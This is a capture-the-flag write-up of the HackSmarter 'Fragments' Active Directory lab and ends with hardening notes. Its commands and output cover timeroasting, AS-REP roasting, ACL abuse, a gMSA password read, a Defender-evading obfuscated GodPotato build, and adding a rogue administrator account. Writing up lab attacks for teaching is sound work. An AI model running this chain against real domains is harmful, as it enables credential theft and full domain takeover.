# HackSmarter Labs — Fragments

| | |
|---|---|
| **Target** | `10.1.32.43` |
| **Hostname** | `DC01.fragments.local` |
| **Domain** | `fragments.local` |
| **Operating system** | Windows Server 2025 Standard Evaluation (Build 26100, 24H2) |
| **Lab** | Fragments — HackSmarter Labs |
| **Completed** | 2026-12-26 |

## Flags

- **user.txt:** `HSM{***********************}`
- **root.txt:** `HSM{**************************}`

## Summary

Fragments is a single-domain-controller Active Directory lab. No credentials were supplied at the start, but an anonymous NFS export (`/incidents`) leaked incident-response notes and the `FRG0310$` machine account name. Timeroasting that machine account and cracking its password gave a foothold in SYSVOL, where a Group Policy Preferences file contained the password for a domain user. That user had a WinRM session and a saved password vault in Opera GX bookmarks, which exposed two more accounts.

From there, ACL abuse led through `o.rodrigo` (AS-REP roast), the `PROD$` gMSA (managed password read), and `d.goggins` (logonHours cleared). `d.goggins` added itself to `ADMINACCS`, which had GenericAll on `sharedadmin`. `sharedadmin` was in `Protected Users` and `Account Operators`; after resetting its password and getting a Kerberos TGT, I used its Account Operators rights to add `c.white` to `IIS_IUSRS`. That granted `SeImpersonatePrivilege`. An InvisibilityCloak-obfuscated GodPotato build (`BobTato.exe`) turned that into `NT AUTHORITY\SYSTEM`, which was used to create a new domain account `bob` in `BUILTIN\Administrators` and read `root.txt`.

## Credentials recovered during the lab

| Account | Secret | Source |
|---|---|---|
| `FRG0310$` | `supercalifradualisticexpialidoutious` | NFS incident log + timeroasting |
| `c.white` | `ESwXHXweG!` | GPP `Groups.xml` + password spray |
| `j.woods` | `hpFqULtQoY!` | Opera GX `vaultData` |
| `d.goggins` | `HiO5n449W36!` | Opera GX `vaultData` (blocked by `logonHours`) |
| `o.rodrigo` | `nohacking!` | AS-REP roast + hashcat |
| `PROD$` | NT hash `4cda7dc98199b742592c9da1b202415f` | `ReadGMSAPassword` via `Management` |
| `sharedadmin` | Reset to `Pwned123@!` | `GenericAll` via `ADMINACCS` |
| `bob` | `Pwned123@!` | Created by `BobTato.exe` running as SYSTEM |

---

## 1. Reconnaissance

I started with a full TCP port scan and a direct TCP reachability check. The target is a domain controller with the usual AD ports plus NFS and WinRM:

| Port | Service |
|---|---|
| 53/tcp | DNS |
| 88/tcp | Kerberos |
| 111/tcp | rpcbind |
| 135/tcp | MSRPC |
| 139/tcp | NetBIOS session |
| 389/tcp | LDAP |
| 445/tcp | SMB |
| 464/tcp | kpasswd |
| 636/tcp | LDAPS |
| 2049/tcp | NFS |
| 3268/tcp | Global Catalog |
| 3269/tcp | Global Catalog SSL |
| 3389/tcp | RDP |
| 5985/tcp | WinRM |

```bash
nmap -Pn -p- --min-rate 3000 -T4 10.1.32.43 -oN nmap_allports.txt
```

The fast SYN scan and verbose service probes returned some inconsistent "filtered" states. A direct TCP connect check confirmed the full list above (saved as `port_check.txt`). SMB signing was enabled and required; RDP's certificate was issued to `DC01.fragments.local`. NetExec identified the host as `DC01` in `fragments.local`, Windows Server 2025 Build 26100 (x64).

### NFS export

`showmount` showed a single export, and NetExec's NFS module listed two readable incident-response files:

```bash
showmount -e 10.1.32.43
# Export list for 10.1.32.43:
# /incidents (everyone)

nxc nfs 10.1.32.43 --enum-shares
```

```text
[+] /incidents
UID        Perms    File Size      File Path                          Access List
---        -----    ---------      ---------                          -----------
4294967294 r-x      647.0B         /incidents/IR_20260122_ACC.log     Everyone
4294967294 r-x      1.3KB          /incidents/IR_20260202_FRG0310.log Everyone
```

Both files were readable with the unauthenticated NFS client:

```bash
nxc nfs 10.1.32.43 --share /incidents --cat /IR_20260122_ACC.log
nxc nfs 10.1.32.43 --share /incidents --cat /IR_20260202_FRG0310.log
```

Key clues from the logs:

- `IR_20260122_ACC.log` — a user account was broken while an administrator was modifying account attributes. This describes the disabled `o.rodrigo` account found later.
- `IR_20260202_FRG0310.log` — `System: FRG0310.fragments.local`, a Windows 11 workstation associated with a Defender alert and "local credential caching anomalies". This gave me the machine account name `FRG0310$`, which became the first lead.

---

## 2. Timeroasting `FRG0310$`

Windows' MS-SNTP authentication lets a machine account's password hash be tested by an unauthenticated client. NetExec's `timeroast` module requested hashes for the domain's machine accounts:

```bash
nxc smb 10.1.32.43 -M timeroast
```

```text
1000:$sntp-ms$ea928dfce37cb2ca284e1187827fa462$1c0111e9...
1103:$sntp-ms$f105cd4a87c669fd1ef1007980b38975$1c0111e9...
1105:$sntp-ms$1451f3d6d70375ed998b438fd369e3e5$1c0111e9...
```

A RID brute force later confirmed the mapping:

```text
1000: FRAGMENTS\DC01$ (SidTypeUser)
1103: FRAGMENTS\FRG0310$ (SidTypeUser)
1105: FRAGMENTS\PROD$ (SidTypeUser)
```

I extracted RID 1103's hash and cracked it with hashcat mode `31300` and `rockyou.txt`:

```bash
grep '^1103:' timeroast_hashes.txt > timeroast_1103.txt
hashcat -m 31300 -a 0 --username timeroast_1103.txt \
  /usr/share/wordlists/rockyou.txt \
  -o timeroast_cracked.txt --potfile-path ./hashcat.potfile --quiet
```

Cracked credential:

```text
FRG0310$ : supercalifradualisticexpialidoutious
```

Authentication as the machine account succeeded over LDAP and SMB:

```bash
nxc ldap 10.1.32.43 -u 'FRG0310$' -p 'supercalifradualisticexpialidoutious'
```

```text
LDAP 10.1.32.43 389 DC01 [+] fragments.local\FRG0310$:supercalifradualisticexpialidoutious
```

---

## 3. SYSVOL GPP password, RID enumeration, and password spray

`FRG0310$` could read the `NETLOGON` and `SYSVOL` shares. The `gpp_password` module found a Groups preference file in SYSVOL:

```bash
nxc smb 10.1.32.43 -u 'FRG0310$' -p 'supercalifradualisticexpialidoutious' -M gpp_password
```

```text
[*] Found fragments.local/Policies/{EDFFE4E4-762D-47E5-85E7-B52950A90149}/Machine/Preferences/Groups/Groups.xml
```

I downloaded and inspected the file:

```bash
nxc smb 10.1.32.43 -u 'FRG0310$' -p 'supercalifradualisticexpialidoutious' \
  --share SYSVOL \
  --get-file '/fragments.local/Policies/{EDFFE4E4-762D-47E5-85E7-B52950A90149}/Machine/Preferences/Groups/Groups.xml' \
  Groups.xml
```

The password was not in a `cpassword` attribute but in plain text in the group description:

```xml
<Group ... name="FRG-Admin" ...>
  <Properties action="U" newName="" description="ESwXHXweG!" ... />
</Group>
```

The machine account could enumerate domain users via RID brute force:

```bash
nxc smb 10.1.32.43 -u 'FRG0310$' -p 'supercalifradualisticexpialidoutious' --rid
```

```text
1000: FRAGMENTS\DC01$
1103: FRAGMENTS\FRG0310$
1105: FRAGMENTS\PROD$
```

The full username list recovered from the RID output was saved in `users.txt`:

```text
Administrator
c.white
DC01$
d.goggins
FRG0310$
Guest
j.woods
krbtgt
o.rodrigo
PROD$
sharedadmin
```

I sprayed the GPP password against the user list with LDAP. Only `c.white` accepted it:

```bash
nxc ldap 10.1.32.43 -u users.txt -p 'ESwXHXweG!' --continue-on-success
```

```text
[+] fragments.local\c.white:ESwXHXweG!
```

### User shell and user flag

`c.white` had WinRM access:

```bash
nxc winrm 10.1.32.43 -u c.white -p 'ESwXHXweG!' \
  -x 'whoami; hostname; Get-Content C:\Users\c.white\Desktop\user.txt'
```

```text
fragments\c.white
DC01
HSM{***********************}
```

**user.txt:** `HSM{***********************}`

---

## 4. Opera GX bookmarks and the password vault

Before changing anything, I recorded `c.white`'s privileges. The account had no impersonation rights:

```text
SeMachineAccountPrivilege
SeChangeNotifyPrivilege
SeIncreaseWorkingSetPrivilege
```

The reference writeup used HackBrowserData to extract Opera GX data. I took the shorter route and pulled the browser's `Bookmarks` file directly from the user's profile over WinRM:

```powershell
Get-ChildItem -Path "C:\Users\c.white\AppData\Roaming\Opera GX Stable" -Recurse -Force -File |
  Where-Object { $_.Name -match "Bookmark|Login Data|Local State|Cookies" } |
  ForEach-Object { $_.FullName }
```

```text
C:\Users\c.white\AppData\Roaming\Opera GX Stable\Default\Bookmarks
```

The 26 KB file was base64-encoded through PowerShell, captured, and decoded locally. It contained a "My Vault" bookmark pointing to a password manager whose `vaultData` parameter held a base64-encoded JSON export:

```text
https://passwordmgmt.framgents.local/?vaultData=ew0KICAiY29tcGFueSI6...
```

> The lab bookmark contains the typo `framgents.local`; it did not need to be visited. The vault is in the URL itself.

Decoding the parameter produced JSON (with trailing commas). The relevant entries were:

```json
{
  "company": "Fragments Inc.",
  "domain": "fragments.local",
  "description": "Internal corporate password vault - CONFIDENTIAL",
  "passwords": [
    {
      "username": "j.woods",
      "display_name": "Jordan Woods",
      "title": "Senior Network Architect",
      "password": "hpFqULtQoY!"
    },
    {
      "username": "d.goggins",
      "display_name": "David DG. Goggins",
      "title": "Security Operations Lead",
      "password": "HiO5n449W36!"
    }
  ]
}
```

`j.woods` authenticated normally. `d.goggins` returned `STATUS_INVALID_LOGON_HOURS`:

```text
SMB 10.1.32.43 445 DC01 [-] fragments.local\d.goggins:... STATUS_INVALID_LOGON_HOURS
```

That restriction was later removed after abusing `PROD$`'s write permission on `d.goggins`.

---

## 5. `j.woods` → `o.rodrigo` (GenericWrite + AS-REP roast)

`bloodyAD` enumerated the ACLs writable by `j.woods`:

```bash
JW='hpFqULtQoY!'
bloodyAD --host 10.1.32.43 -d fragments.local -u j.woods -p "$JW" get writable
```

```text
distinguishedName: CN=Olivia OR. Rodrigo,CN=Users,DC=fragments,DC=local
permission: WRITE
```

The target account was disabled and was a member of `Management`:

```bash
bloodyAD --host 10.1.32.43 -d fragments.local -u j.woods -p "$JW" \
  get object o.rodrigo --attr userAccountControl,memberOf
```

```text
distinguishedName: CN=Olivia OR. Rodrigo,CN=Users,DC=fragments,DC=local
memberOf: CN=Management,CN=Users,DC=fragments,DC=local
userAccountControl: ACCOUNTDISABLE; NORMAL_ACCOUNT; DONT_EXPIRE_PASSWORD
```

Because `j.woods` had `WRITE` over `o.rodrigo`, I re-enabled the account and set `DONT_REQ_PREAUTH`:

```bash
bloodyAD --host 10.1.32.43 -d fragments.local -u j.woods -p "$JW" \
  remove uac o.rodrigo -f ACCOUNTDISABLE

bloodyAD --host 10.1.32.43 -d fragments.local -u j.woods -p "$JW" \
  add uac o.rodrigo -f DONT_REQ_PREAUTH
```

Verification:

```text
userAccountControl: NORMAL_ACCOUNT; DONT_EXPIRE_PASSWORD; DONT_REQ_PREAUTH
```

With pre-authentication not required, `o.rodrigo` could be AS-REP roasted:

```bash
nxc ldap 10.1.32.43 -u j.woods -p "$JW" --asreproast ASREProastables.txt
```

The resulting `$krb5asrep$23$o.rodrigo@FRAGMENTS.LOCAL:...` hash was cracked with hashcat mode `18200` and `rockyou.txt`:

```bash
hashcat -m 18200 -a 0 ASREProastables.txt /usr/share/wordlists/rockyou.txt \
  -o asrep_cracked.txt --potfile-path ./hashcat.potfile --quiet
```

```text
o.rodrigo : nohacking!
```

Authentication as `o.rodrigo` succeeded:

```bash
nxc smb 10.1.32.43 -u o.rodrigo -p 'nohacking!'
```

```text
SMB 10.1.32.43 445 DC01 [+] fragments.local\o.rodrigo:nohacking!
```

---

## 6. `o.rodrigo` → `PROD$` (ReadGMSAPassword)

`o.rodrigo` was a member of `Management`, which had `ReadGMSAPassword` over the `PROD$` group-managed service account. Reading `msDS-ManagedPassword`:

```bash
OR='nohacking!'
bloodyAD --host 10.1.32.43 -d fragments.local -u o.rodrigo -p "$OR" \
  get object 'PROD$' --attr msDS-ManagedPassword
```

```text
distinguishedName: CN=PROD,CN=Managed Service Accounts,DC=fragments,DC=local
msDS-ManagedPassword.NT: 4cda7dc98199b742592c9da1b202415f
msDS-ManagedPassword.B64ENCODED: lCQzJe1xDio7pEnG91Le3TZfQ+owoVNE1lHKdid9umAA...
```

The NT hash authenticated as `PROD$`:

```bash
PH='4cda7dc98199b742592c9da1b202415f'
nxc smb 10.1.32.43 -u 'PROD$' -H "$PH"
```

```text
SMB 10.1.32.43 445 DC01 [+] fragments.local\PROD$:4cda7dc98199b742592c9da1b202415f
```

---

## 7. `PROD$` → `d.goggins` (clear `logonHours`)

`PROD$` had `WRITE` permission over `d.goggins`:

```bash
bloodyAD --host 10.1.32.43 -d fragments.local -u 'PROD$' -p ":$PH" get writable
```

```text
distinguishedName: CN=David DG. Goggins,CN=Users,DC=fragments,DC=local
permission: WRITE
```

The account's `logonHours` attribute was 21 null bytes, which is why logon failed:

```bash
bloodyAD --host 10.1.32.43 -d fragments.local -u 'PROD$' -p ":$PH" \
  get object d.goggins --attr logonHours,userAccountControl,memberOf
```

```text
logonHours: \u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000
memberOf: CN=SOC,CN=Users,DC=fragments,DC=local
userAccountControl: NORMAL_ACCOUNT; DONT_EXPIRE_PASSWORD
```

Clearing the attribute removed the logon-hour restriction:

```bash
bloodyAD --host 10.1.32.43 -d fragments.local -u 'PROD$' -p ":$PH" \
  set object d.goggins logonHours
```

After the change, `logonHours` was empty and the vault password worked:

```bash
nxc smb 10.1.32.43 -u d.goggins -p 'HiO5n449W36!'
```

```text
SMB 10.1.32.43 445 DC01 [+] fragments.local\d.goggins:HiO5n449W36!
```

---

## 8. `d.goggins` → `sharedadmin` (ADMINACCS → GenericAll)

`d.goggins` was a member of `SOC`. Using that access, it could add itself to the `ADMINACCS` group:

```bash
DG='HiO5n449W36!'
bloodyAD --host 10.1.32.43 -d fragments.local -u d.goggins -p "$DG" \
  add groupMember 'adminaccs' 'd.goggins'
```

```text
[+] d.goggins added to adminaccs
```

Verification:

```bash
bloodyAD --host 10.1.32.43 -d fragments.local -u d.goggins -p "$DG" \
  get object d.goggins --attr memberOf
```

```text
memberOf: CN=ADMINACCS,DC=fragments,DC=local; CN=SOC,CN=Users,DC=fragments,DC=local
```

`ADMINACCS` had `GenericAll` over `sharedadmin`, so I inspected `sharedadmin` before modifying it:

```bash
bloodyAD --host 10.1.32.43 -d fragments.local -u d.goggins -p "$DG" \
  get object sharedadmin --attr userAccountControl,memberOf,servicePrincipalName
```

```text
distinguishedName: CN=sharedadmin,CN=Users,DC=fragments,DC=local
memberOf: CN=ADMINACCS,DC=fragments,DC=local; CN=Protected Users,CN=Users,DC=fragments,DC=local; CN=Account Operators,CN=Builtin,DC=fragments,DC=local
userAccountControl: NORMAL_ACCOUNT; DONT_EXPIRE_PASSWORD
```

I reset the password through the delegation:

```bash
bloodyAD --host 10.1.32.43 -d fragments.local -u d.goggins -p "$DG" \
  set password 'sharedadmin' 'Pwned123@!'
```

Because `sharedadmin` is in `Protected Users`, NTLM is not usable for it. I requested a Kerberos TGT with Impacket:

```bash
PYTHONNOUSERSITE=1 /usr/bin/impacket-getTGT \
  'fragments.local/sharedadmin:Pwned123@!' \
  -dc-ip 10.1.32.43
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies
[*] Saving ticket in sharedadmin.ccache
```

The host resolver did not resolve `DC01.fragments.local`, so I used a private mount namespace with a custom hosts entry and exported the ccache. The `--kdcHost` flag was required; without it NetExec tried to contact `FRAGMENTS.LOCAL:88` as a hostname.

```bash
KRB5CCNAME=$PWD/sharedadmin.ccache \
  nxc smb DC01.fragments.local --use-kcache \
  --kdcHost DC01.fragments.local --shares
```

```text
SMB DC01.fragments.local 445 DC01 [+] FRAGMENTS.LOCAL\sharedadmin from ccache
SMB DC01.fragments.local 445 DC01 [*] Enumerated shares
...
IPC$       READ
NETLOGON   READ
SYSVOL     READ
```

In a normal environment, add the following to `/etc/hosts` before running the NetExec command:

```text
10.1.32.43 DC01.fragments.local
```

---

## 9. `sharedadmin` → `IIS_IUSRS` → `SeImpersonatePrivilege`

As a member of `Account Operators`, `sharedadmin` had write access over a large number of built-in groups. The `get writable` output included:

```text
distinguishedName: CN=IIS_IUSRS,CN=Builtin,DC=fragments,DC=local
permission: CREATE_CHILD; WRITE
```

I added `c.white` to `IIS_IUSRS`:

```bash
bloodyAD --host DC01.fragments.local -d fragments.local \
  -k ccache=/home/matthew/HackSmarter/fragments/sharedadmin.ccache \
  add groupMember "IIS_IUSRS" "c.white"
```

`IIS_IUSRS` membership granted `SeImpersonatePrivilege` to a new logon session. Reconnecting as `c.white` showed the group and the new privilege:

```bash
CW='ESwXHXweG!'
nxc winrm 10.1.32.43 -u c.white -p "$CW" \
  -x 'whoami /groups | findstr /i IIS; whoami /priv'
```

```text
BUILTIN\IIS_IUSRS    Alias    S-1-5-32-568    Mandatory group, Enabled by default, Enabled group
...
SeImpersonatePrivilege    Impersonate a client after authentication    Enabled
```

`whoami /priv` before the change:

```text
SeMachineAccountPrivilege
SeChangeNotifyPrivilege
SeIncreaseWorkingSetPrivilege
```

After:

```text
SeMachineAccountPrivilege
SeChangeNotifyPrivilege
SeImpersonatePrivilege
SeIncreaseWorkingSetPrivilege
```

---

## 10. `SeImpersonatePrivilege` → SYSTEM with an obfuscated GodPotato (`BobTato.exe`)

The target is Windows Server 2025 Build 26100 and Windows Defender (`WinDefend`) was running. The reference writeup notes that stock Potato binaries were detected by Defender, and that an obfuscated GodPotato build named BobTato succeeded. I reproduced that build from source on Linux:

```bash
mkdir -p build && cd build
git clone --depth 1 https://github.com/BeichenDream/GodPotato.git
git clone --depth 1 https://github.com/h4wkst3r/InvisibilityCloak.git

mkdir -p work && cp -a GodPotato work/GodPotato
```

A minimal `GodPotato.sln` was added to the copied project so InvisibilityCloak could identify the project name and GUID. Then the obfuscation was applied:

```bash
python3 InvisibilityCloak/InvisibilityCloak.py -d work -n BobTato -m reverse
```

This renamed the namespace/classes and obfuscated strings using the `reverse` method. The original project targeted .NET Framework 2.0 and was a library project, so I replaced `BobTato.csproj` with a small SDK-style project targeting `net48`, set `OutputType` to `Exe`, and disabled generated assembly info:

```xml
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <OutputType>Exe</OutputType>
    <TargetFramework>net48</TargetFramework>
    <RootNamespace>BobTato</RootNamespace>
    <AssemblyName>BobTato</AssemblyName>
    <GenerateAssemblyInfo>false</GenerateAssemblyInfo>
    <Deterministic>true</Deterministic>
    <DebugType>none</DebugType>
    <Optimize>true</Optimize>
    <AppendTargetFrameworkToOutputPath>false</AppendTargetFrameworkToOutputPath>
    <LangVersion>latest</LangVersion>
  </PropertyGroup>
  <ItemGroup>
    <PackageReference Include="Microsoft.NETFramework.ReferenceAssemblies.net48" Version="1.0.3" PrivateAssets="all" />
  </ItemGroup>
  <ItemGroup>
    <Reference Include="System.Data" />
    <Reference Include="System.Xml" />
  </ItemGroup>
</Project>
```

The old `app.config` targeted the .NET 2.0 runtime, so it was removed. The project built cleanly with the .NET 6 SDK's Roslyn compiler:

```bash
cd work/BobTato
dotnet build BobTato.csproj -c Release
```

```text
Build succeeded.
    4 Warning(s)
    0 Error(s)

BobTato -> /home/matthew/HackSmarter/fragments/build/work/BobTato/bin/Release/BobTato.exe
```

The final `BobTato.exe` is 58,880 bytes. It was uploaded through Evil-WinRM (as `c.white`) into the user's Temp directory:

```text
*Evil-WinRM* PS C:\Users\c.white\AppData\Local\Temp> upload /home/matthew/HackSmarter/fragments/build/work/BobTato/bin/Release/BobTato.exe
Info: Uploading ... to C:\Users\c.white\AppData\Local\Temp\BobTato.exe
Info: Upload successful!
```

Running it with `whoami` confirmed the token transition:

```powershell
.\BobTato.exe -cmd "cmd /c whoami"
```

```text
[*] Start PipeServer
[*] CreateNamedPipe \\.\pipe\BobTato\pipe\epmapper
[*] Trigger RPCSS
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 336 Token:0x576  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 3016
```

GodPotato does not print the child command's output; the exploit log itself confirms `[*] CurrentUser: NT AUTHORITY\SYSTEM`. I used that SYSTEM context to create a new domain account and add it to the built-in `Administrators` group:

```powershell
.\BobTato.exe -cmd "net user bob Pwned123@! /add"
```

```text
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 1476
The command completed successfully.
```

```powershell
.\BobTato.exe -cmd "net localgroup Administrators bob /add"
```

```text
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 4576
The command completed successfully.
```

---

## 11. Root

The new `bob` account authenticated over WinRM and was a member of `BUILTIN\Administrators`:

```bash
nxc winrm 10.1.32.43 -u bob -p 'Pwned123@!' -X \
  'whoami; whoami /groups | findstr /i Administrators; Get-Content C:\Users\Administrator\Desktop\root.txt'
```

```text
[+] fragments.local\bob:Pwned123@! (Pwn3d!)
fragments\bob
BUILTIN\Administrators    Alias    S-1-5-32-544    Mandatory group, Enabled by default, Enabled group, Group owner
HSM{**************************}
...
```

LDAP confirmed the new account and its group membership:

```bash
bloodyAD --host 10.1.32.43 -d fragments.local -u bob -p 'Pwned123@!' \
  get object bob --attr distinguishedName,memberOf,userAccountControl
```

```text
distinguishedName: CN=bob,CN=Users,DC=fragments,DC=local
memberOf: CN=Administrators,CN=Builtin,DC=fragments,DC=local
userAccountControl: NORMAL_ACCOUNT
```

**root.txt:** `HSM{**************************}`

---

## 12. Detection and hardening notes

- **Anonymous NFS exports on a DC:** `/incidents` was world-readable and exposed the `FRG0310$` machine account name and clues about broken account attributes. Remove NFS from domain controllers or strictly restrict exports by host and UID.
- **Timeroasting:** The `FRG0310$` machine account had a crackable dictionary password. Machine account passwords should remain random and managed; restrict NTP (UDP 123) to trusted hosts and alert on anomalous MS-SNTP requests.
- **SYSVOL GPP:** The `FRG-Admin` preference object contained a plaintext password in its `description` attribute. Remove cpassword/plaintext secrets from GPP and migrate to LAPS or another managed local-administrator solution.
- **ACL hygiene:** `j.woods` had `WRITE` over `o.rodrigo`, `PROD$` had `WRITE` over `d.goggins`, and `d.goggins` could self-add to `ADMINACCS`. Review write permissions over user objects and group membership rights, especially across tier boundaries.
- **`logonHours` is not a security control:** It blocked `d.goggins` only until an account with `WRITE` cleared the attribute. Use account disablement or stronger controls where a real restriction is needed.
- **Protected Users:** Membership blocks NTLM, but the account was still usable over Kerberos after its password was reset through delegated rights. Limit `GenericAll` on privileged accounts and audit password resets of Protected Users members.
- **Account Operators:** `sharedadmin` could modify built-in groups including `IIS_IUSRS`. Membership in `IIS_IUSRS` granted `SeImpersonatePrivilege`, enabling the potato attack. Remove unnecessary built-in group memberships and avoid granting impersonation privileges to standard users.
- **Defender evasion:** The obfuscated GodPotato build executed while `WinDefend` was running. Endpoint controls such as application allow-listing, ASR rules, and monitoring unsigned .NET executables provide additional defense in depth.

---

## 13. Evidence and artifacts

All work was performed from `~/HackSmarter/fragments`. Key artifacts:

| Stage | Files |
|---|---|
| Recon | `nmap_allports.txt`, `nmap_services.txt`, `port_check.txt`, `showmount.txt`, `nxc_nfs_shares.txt`, `IR_20260122_ACC.nxc.txt`, `IR_20260202_FRG0310.nxc.txt` |
| Timeroasting | `timeroast_nxc.txt`, `timeroast_hashes.txt`, `timeroast_1103.txt`, `timeroast_cracked.txt` |
| GPP and spray | `nxc_gpp_password.txt`, `Groups.xml`, `rid_brute.txt`, `users.txt`, `password_spray.txt` |
| User flag | `nxc_winrm_cwhite_userflag.txt` |
| Browser vault | `Bookmarks`, `bookmarks_urls.txt`, `vault_url.txt`, `vault_decoded.json`, `vault_decoded_clean.json`, `vault_decoded_pretty.txt`, `decode_vault.py` |
| ACL abuse | `bloodad_jwoods_writable.txt`, `bloodad_orodrigo_before.txt`, `bloodad_orodrigo_enable.txt`, `bloodad_orodrigo_asrep.txt`, `bloodad_orodrigo_after.txt`, `ASREProastables.txt`, `asrep_cracked.txt` |
| gMSA and logonHours | `bloodad_prod_gmsa.txt`, `bloodad_prod_writable.txt`, `bloodad_dgoggins_before.txt`, `bloodad_dgoggins_clear_hours.txt`, `bloodad_dgoggins_after.txt` |
| ADMINACCS and sharedadmin | `bloodad_add_adminaccs.txt`, `bloodad_dgoggins_memberof_after.txt`, `bloodad_sharedadmin_before.txt`, `bloodad_set_sharedadmin_pw.txt`, `gettgt_sharedadmin.txt`, `nxc_smb_sharedadmin_kcache.txt` |
| IIS_IUSRS and privileges | `bloodad_sharedadmin_writable.txt`, `bloodad_add_iisiusrs_cwhite.txt`, `winrm_cwhite_privs_before.txt`, `winrm_cwhite_privs_after.txt`, `winrm_defender_status.txt` |
| BobTato build | `BobTato.exe`, `build/invisibilitycloak_run.txt`, `build/bobtato_build_attempt2.txt`, `build/work/BobTato/` |
| SYSTEM and root | `winrm_bobtato_whoami.txt`, `nxc_winrm_bob_rootflag.txt`, `bloodad_bob_object.txt`, `nxc_ldap_bob.txt` |
| Flags | `flags.txt` |

The `.jpg` and `.png` files created during the tool build (GodPotato README images) were removed after completion, as requested.
